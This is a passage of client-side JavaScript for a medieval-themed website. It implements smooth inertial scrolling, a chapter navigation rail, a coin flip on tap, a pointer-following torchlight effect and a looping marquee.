    pk.animate([{ transform: T(P[0]), opacity: 0 }, { opacity: 1, offset: 0.08 }, { transform: T(P[1]), offset: 0.5 }, { transform: T(P[2]), opacity: 1, offset: 0.92 }, { transform: T(P[2]), opacity: 0 }], { duration: 2400, easing: "cubic-bezier(.45,0,.2,1)" }).onfinish = () => pk.remove();
  }, 900);
}

/* ---------- inertial scroll (mouse wheel, desktop only) ---------- */
if (!still && matchMedia("(pointer:fine)").matches) {
  let target = scrollY, cur = scrollY, running = false, own = 0;
  const max = () => document.documentElement.scrollHeight - innerHeight;
  const step = () => { cur += (target - cur) * 0.1; if (Math.abs(target - cur) < 0.4) { cur = target; running = false; } own++; scrollTo(0, cur); if (running) requestAnimationFrame(step); };
  addEventListener("wheel", (e) => {
    if (e.ctrlKey || Math.abs(e.deltaX) > Math.abs(e.deltaY)) return;
    for (let n = e.target; n && n !== document.body; n = n.parentElement) { if (n.scrollHeight > n.clientHeight + 2 && /(auto|scroll)/.test(getComputedStyle(n).overflowY)) return; }
    e.preventDefault(); if (!running) target = cur = scrollY;
    target = Math.max(0, Math.min(max(), target + (e.deltaMode === 1 ? e.deltaY * 40 : e.deltaY)));
    if (!running) { running = true; requestAnimationFrame(step); }
  }, { passive: false });
  addEventListener("scroll", () => { if (own) { own--; return; } if (!running) target = cur = scrollY; }, { passive: true });
  // in-page links glide the same way
  document.addEventListener("click", (e) => { const a = e.target.closest('a[href^="#"]'); if (!a) return; const el = document.getElementById(a.getAttribute("href").slice(1)); if (!el) return;
    e.preventDefault(); target = Math.max(0, Math.min(max(), el.getBoundingClientRect().top + scrollY - 64)); cur = scrollY; if (!running) { running = true; requestAnimationFrame(step); } history.replaceState(null, "", a.getAttribute("href")); });
}
// tap to flip the coin on touch screens
document.querySelector(".coin")?.addEventListener("click", (e) => e.currentTarget.classList.toggle("flip"));

// chapter rail: one mark per chapter, the current one lit
(() => {
  const rail = document.getElementById("rail"); if (!rail) return;
  const CH = [["chronicle","I","Chronicle"],["threat","II","The siege"],["order","III","The order"],["trial","IV","The trial"],["scan","V","Scanner"],["gate","VI","Gatehouse"],["knights","VII","AI knights"],["tithe","VIII","The tithe"],["verify","IX","The seal"],["faq","X","Council"]].filter(([id]) => document.getElementById(id));
  rail.innerHTML = CH.map(([id, n, t]) => '<a href="#' + id + '" data-id="' + id + '"><span>' + n + " · " + t + "</span><i></i></a>").join("");
  const links = [...rail.querySelectorAll("a")], hero = document.getElementById("hero");
  const pick = () => { const mid = innerHeight * 0.45; let cur = null;
    for (const [id] of CH) { const r = document.getElementById(id).getBoundingClientRect(); if (r.top <= mid && r.bottom > mid) cur = id; }
    links.forEach((a) => a.classList.toggle("cur", a.dataset.id === cur));
    rail.classList.toggle("on", hero ? hero.getBoundingClientRect().bottom < innerHeight * 0.4 : true); };
  let q = false; addEventListener("scroll", () => { if (!q) { q = true; requestAnimationFrame(() => { q = false; pick(); }); } }, { passive: true }); pick();
})();
// torchlight: a faint warm light that trails the pointer
(() => {
  const t = document.getElementById("torch"); if (!t || still || !matchMedia("(pointer:fine)").matches) return;
  let x = innerWidth / 2, y = innerHeight / 2, cx = x, cy = y, run = false;
  const tick = () => { cx += (x - cx) * 0.12; cy += (y - cy) * 0.12; t.style.transform = "translate3d(" + cx + "px," + cy + "px,0)"; if (Math.abs(x - cx) + Math.abs(y - cy) > 0.5) requestAnimationFrame(tick); else run = false; };
  addEventListener("pointermove", (e) => { x = e.clientX; y = e.clientY; t.classList.add("on"); if (!run) { run = true; requestAnimationFrame(tick); } }, { passive: true });
  document.addEventListener("pointerleave", () => t.classList.remove("on"));
})();
// the marquee needs two copies to loop seamlessly
document.querySelectorAll(".marq-in").forEach((m) => { m.innerHTML += m.innerHTML; });
})();
